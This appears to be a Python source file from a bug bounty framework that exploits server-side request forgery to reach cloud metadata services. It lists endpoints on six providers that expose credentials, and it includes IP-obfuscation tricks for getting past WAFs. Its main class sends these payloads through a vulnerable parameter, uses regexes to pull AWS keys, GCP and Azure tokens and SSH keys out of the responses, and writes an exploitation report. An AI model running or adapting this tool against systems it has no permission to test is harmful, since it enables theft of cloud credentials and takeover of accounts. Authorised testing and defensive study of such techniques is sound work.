"""
BBRAH SSRF Cloud Metadata Smuggling Engine
============================================
Sources:
  - SSRFmap modules/aws.py (L1-L37) — AWS IMDS endpoint enumeration
    Diff-based response comparison to detect metadata access
  - SSRFmap modules/gce.py (L1-L28) — GCP metadata endpoint enumeration
    Service account token extraction via metadata.google.internal
  - SSRFmap core/ssrf.py — Multi-level encoding bypass (1-5)
    IP obfuscation: 127.0.0.1 → [::] → 0000:: → decimal → octal
  - Roger SSRF (jrabbit00/roger-ssrf, 2026) — 25+ SSRF payloads
    Advanced bypass techniques for WAF evasion

Integration: BBRAH Autonomous Bug Bounty Framework
License: MIT (derived components retain original licenses)
"""

import re
import json
import ipaddress
import socket
import struct
from dataclasses import dataclass, field
from enum import Enum
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import quote, urlparse

import requests


# ═══════════════════════════════════════════════════════════════
# 1. CLOUD METADATA ENDPOINT DATABASE
# ═══════════════════════════════════════════════════════════════

@dataclass
class CloudMetadataEndpoint:
    """A cloud metadata endpoint to probe via SSRF."""
    provider: str       # "aws", "gcp", "azure", "digitalocean", "alibaba"
    host: str
    path: str
    port: int = 80
    headers: Dict[str, str] = field(default_factory=dict)
    description: str = ""
    sensitive: bool = False     # True if contains credentials


class CloudMetadataRegistry:
    """
    Comprehensive cloud metadata endpoint registry.
    Based on SSRFmap modules (aws.py, gce.py, alibaba.py, digitalocean.py).
    """

    ENDPOINTS: List[CloudMetadataEndpoint] = []

    @classmethod
    def initialize(cls):
        """Build the registry from SSRFmap module data."""

        # ── AWS (IMDSv1 & IMDSv2) ──
        # Source: SSRFmap modules/aws.py L22-L37
        aws_endpoints = [
            ("latest/user-data", True),
            ("latest/meta-data/ami-id", False),
            ("latest/meta-data/hostname", False),
            ("latest/meta-data/public-keys/0/openssh-key", True),
            ("latest/meta-data/iam/security-credentials/", True),
            ("latest/meta-data/iam/security-credentials/ecsInstanceRole", True),
            ("latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance", True),
            ("latest/dynamic/instance-identity/document", False),
        ]
        for path, sensitive in aws_endpoints:
            cls.ENDPOINTS.append(CloudMetadataEndpoint(
                provider="aws", host="169.254.169.254", path=path,
                headers={}, sensitive=sensitive,
                description=f"AWS IMDS: {path}",
            ))

        # ── GCP ──
        # Source: SSRFmap modules/gce.py L22-L28
        gcp_endpoints = [
            ("computeMetadata/v1beta1/project/attributes/ssh-keys?alt=json", True),
            ("computeMetadata/v1beta1/instance/service-accounts/default/token", True),
            ("computeMetadata/v1beta1/instance/attributes/kube-env?alt=json", True),
            ("computeMetadata/v1beta1/instance/attributes/?recursive=true&alt=json", True),
            ("computeMetadata/v1/instance/service-accounts/default/scopes", False),
        ]
        for path, sensitive in gcp_endpoints:
            cls.ENDPOINTS.append(CloudMetadataEndpoint(
                provider="gcp", host="metadata.google.internal", path=path,
                headers={"Metadata-Flavor": "Google"}, sensitive=sensitive,
                description=f"GCP MDS: {path}",
            ))

        # ── Azure ──
        cls.ENDPOINTS.append(CloudMetadataEndpoint(
            provider="azure", host="169.254.169.254",
            path="metadata/instance?api-version=2021-02-01",
            headers={"Metadata": "true"}, sensitive=True,
        ))
        cls.ENDPOINTS.append(CloudMetadataEndpoint(
            provider="azure", host="169.254.169.254",
            path="metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
            headers={"Metadata": "true"}, sensitive=True,
        ))

        # ── DigitalOcean ──
        cls.ENDPOINTS.append(CloudMetadataEndpoint(
            provider="digitalocean", host="169.254.169.254",
            path="metadata/v1.json", sensitive=True,
        ))

        # ── Alibaba Cloud ──
        cls.ENDPOINTS.append(CloudMetadataEndpoint(
            provider="alibaba", host="100.100.100.200",
            path="latest/meta-data/", sensitive=False,
        ))
        cls.ENDPOINTS.append(CloudMetadataEndpoint(
            provider="alibaba", host="100.100.100.200",
            path="latest/meta-data/ram/security-credentials/", sensitive=True,
        ))

        # ── Oracle Cloud ──
        cls.ENDPOINTS.append(CloudMetadataEndpoint(
            provider="oracle", host="169.254.169.254",
            path="opc/v2/instance/", sensitive=False,
        ))

    @classmethod
    def get_by_provider(cls, provider: str) -> List[CloudMetadataEndpoint]:
        if not cls.ENDPOINTS:
            cls.initialize()
        return [e for e in cls.ENDPOINTS if e.provider == provider]

    @classmethod
    def get_all_providers(cls) -> List[str]:
        if not cls.ENDPOINTS:
            cls.initialize()
        providers = set(e.provider for e in cls.ENDPOINTS)
        return list(providers)


# ═══════════════════════════════════════════════════════════════
# 2. IP OBFUSCATION ENGINE (SSRFmap level 1-5 bypass)
# ═══════════════════════════════════════════════════════════════

class IPObfuscator:
    """
    IP address obfuscation for SSRF WAF bypass.
    Based on SSRFmap --level parameter (1-5).
    Source: SSRFmap README L66-L68
    """

    @staticmethod
    def to_decimal(ip: str) -> str:
        """127.0.0.1 → 2130706433"""
        parts = ip.split(".")
        if len(parts) == 4:
            return str(int(parts[0]) * 16777216 + int(parts[1]) * 65536 +
                       int(parts[2]) * 256 + int(parts[3]))
        return ip

    @staticmethod
    def to_hex(ip: str) -> str:
        """127.0.0.1 → 0x7f000001"""
        parts = ip.split(".")
        if len(parts) == 4:
            return "0x" + "".join(f"{int(p):02x}" for p in parts)
        return ip

    @staticmethod
    def to_octal(ip: str) -> str:
        """127.0.0.1 → 0177.0.0.01"""
        parts = ip.split(".")
        if len(parts) == 4:
            return ".".join(f"0{int(p):o}" for p in parts)
        return ip

    @staticmethod
    def to_ipv6(ip: str) -> str:
        """127.0.0.1 → [::ffff:127.0.0.1]"""
        return f"[::ffff:{ip}]"

    @staticmethod
    def to_short(ip: str) -> str:
        """127.0.0.1 → 127.1 (omit middle zeros)"""
        parts = ip.split(".")
        if len(parts) == 4:
            return ".".join(p for p in parts if p != "0")
        return ip

    @staticmethod
    def dns_rebinding(host: str) -> str:
        """Return a DNS rebinding payload for the given host."""
        return f"{host}.1isaac.127-0-0-1.nip.io"

    @classmethod
    def obfuscate(cls, target: str, level: int = 1) -> List[str]:
        """
        Generate obfuscated versions of a target IP/hostname.
        Level 1-5: increasing obfuscation complexity.
        """
        variants = [target]
        try:
            ipaddress.ip_address(target)
            is_ip = True
        except ValueError:
            is_ip = False

        if not is_ip:
            if level >= 3:
                variants.append(cls.dns_rebinding(target))
            return variants

        if level >= 1:
            variants.append(cls.to_decimal(target))
        if level >= 2:
            variants.append(cls.to_hex(target))
            variants.append(cls.to_ipv6(target))
        if level >= 3:
            variants.append(cls.to_octal(target))
            variants.append(cls.to_short(target))
        if level >= 4:
            # URL-encoded variants
            variants = [quote(v, safe="") for v in variants] + variants
        if level >= 5:
            # Double-encoded
            variants += [quote(quote(v, safe=""), safe="") for v in variants]

        return list(set(variants))


# ═══════════════════════════════════════════════════════════════
# 3. SSRF CLOUD EXPLOITER
# ═══════════════════════════════════════════════════════════════

@dataclass
class SSRFResult:
    """Result from probing a single cloud metadata endpoint."""
    provider: str
    endpoint: str
    payload_used: str
    status_code: int
    response_snippet: str
    credentials_found: bool = False
    extracted_data: Dict[str, str] = field(default_factory=dict)


class SSRFCloudExploiter:
    """
    Probe cloud metadata endpoints through an SSRF-vulnerable parameter.

    Uses SSRFmap's approach:
      1. Get baseline response (empty payload)
      2. Inject cloud metadata requests through the vulnerable parameter
      3. Compare responses — diff ≠ "" → successful metadata access
    """

    CREDENTIAL_PATTERNS = {
        "aws_access_key": r"AccessKeyId.*?([A-Z0-9]{20})",
        "aws_secret_key": r"SecretAccessKey.*?([A-Za-z0-9+/]{40})",
        "aws_token": r"Token.*?([A-Za-z0-9+/=]{100,})",
        "gcp_token": r"\"access_token\"\s*:\s*\"(ya29\.[^\"]+)\"",
        "azure_token": r"\"access_token\"\s*:\s*\"([^\"]+)\"",
        "ssh_private_key": r"-----BEGIN RSA PRIVATE KEY-----[\s\S]*?-----END RSA PRIVATE KEY-----",
        "ssh_public_key": r"ssh-rsa AAAA[^\s]+",
    }

    def __init__(self, ssrf_url: str, ssrf_param: str,
                  method: str = "GET", obfuscation_level: int = 1):
        self.ssrf_url = ssrf_url
        self.ssrf_param = ssrf_param
        self.method = method
        self.obfuscation_level = obfuscation_level
        self._session = requests.Session()
        self.results: List[SSRFResult] = []

    def get_baseline(self) -> str:
        """Get baseline response with empty parameter."""
        try:
            if self.method == "GET":
                resp = self._session.get(self.ssrf_url, timeout=15)
            else:
                resp = self._session.post(self.ssrf_url, timeout=15)
            return resp.text
        except requests.RequestException:
            return ""

    def probe_provider(self, provider: str) -> List[SSRFResult]:
        """Probe all metadata endpoints for a specific cloud provider."""
        baseline = self.get_baseline()
        endpoints = CloudMetadataRegistry.get_by_provider(provider)
        results = []

        for endpoint in endpoints:
            # Build SSRF payload: http://HOST/PATH
            payload = f"http://{endpoint.host}/{endpoint.path}"

            # Generate obfuscated variants
            host_variants = IPObfuscator.obfuscate(endpoint.host, self.obfuscation_level)

            for host_var in host_variants:
                variant_payload = f"http://{host_var}/{endpoint.path}"
                resp = self._send_ssrf(variant_payload)
                if not resp:
                    continue

                diff = self._diff_text(resp.text, baseline)
                if diff:
                    result = SSRFResult(
                        provider=endpoint.provider,
                        endpoint=endpoint.path,
                        payload_used=variant_payload,
                        status_code=resp.status_code,
                        response_snippet=diff[:500],
                    )
                    # Check for credentials
                    for cred_name, pattern in self.CREDENTIAL_PATTERNS.items():
                        match = re.search(pattern, resp.text)
                        if match:
                            result.credentials_found = True
                            result.extracted_data[cred_name] = match.group(1)[:100]
                    results.append(result)
                    break  # Found with this variant, move to next endpoint

        self.results.extend(results)
        return results

    def probe_all_providers(self) -> Dict[str, List[SSRFResult]]:
        """Probe AWS, GCP, Azure, DigitalOcean, Alibaba simultaneously."""
        all_results = {}
        for provider in ["aws", "gcp", "azure", "digitalocean", "alibaba", "oracle"]:
            results = self.probe_provider(provider)
            if results:
                all_results[provider] = results
        return all_results

    def _send_ssrf(self, payload: str) -> Optional[requests.Response]:
        """Send SSRF payload through the vulnerable parameter."""
        try:
            if self.method == "GET":
                return self._session.get(
                    self.ssrf_url,
                    params={self.ssrf_param: payload},
                    timeout=15,
                    allow_redirects=False,
                )
            else:
                return self._session.post(
                    self.ssrf_url,
                    data={self.ssrf_param: payload},
                    timeout=15,
                    allow_redirects=False,
                )
        except requests.RequestException:
            return None

    @staticmethod
    def _diff_text(text: str, baseline: str) -> str:
        """Return portions of text that differ from baseline."""
        if not baseline:
            return text
        if text == baseline:
            return ""
        # Simple diff: remove common prefix/suffix
        return text.replace(baseline, "").strip()

    def generate_report(self) -> str:
        """Generate exploitation report."""
        report = "# SSRF Cloud Metadata Exploitation Report\n\n"
        for r in self.results:
            report += f"## {r.provider.upper()} — {r.endpoint}\n"
            report += f"- **Payload:** `{r.payload_used}`\n"
            report += f"- **Credentials Found:** {r.credentials_found}\n"
            if r.extracted_data:
                for k, v in r.extracted_data.items():
                    report += f"  - `{k}`: `{v}`\n"
            report += f"\n```\n{r.response_snippet[:300]}\n```\n\n"
        return report


# ── Quick demo ─────────────────────────────────────────────────
if __name__ == "__main__":
    CloudMetadataRegistry.initialize()
    print(f"Loaded {len(CloudMetadataRegistry.ENDPOINTS)} cloud metadata endpoints")

    # IP obfuscation demo
    for level in range(1, 6):
        variants = IPObfuscator.obfuscate("169.254.169.254", level=level)
        print(f"Level {level}: {variants[:3]}...")
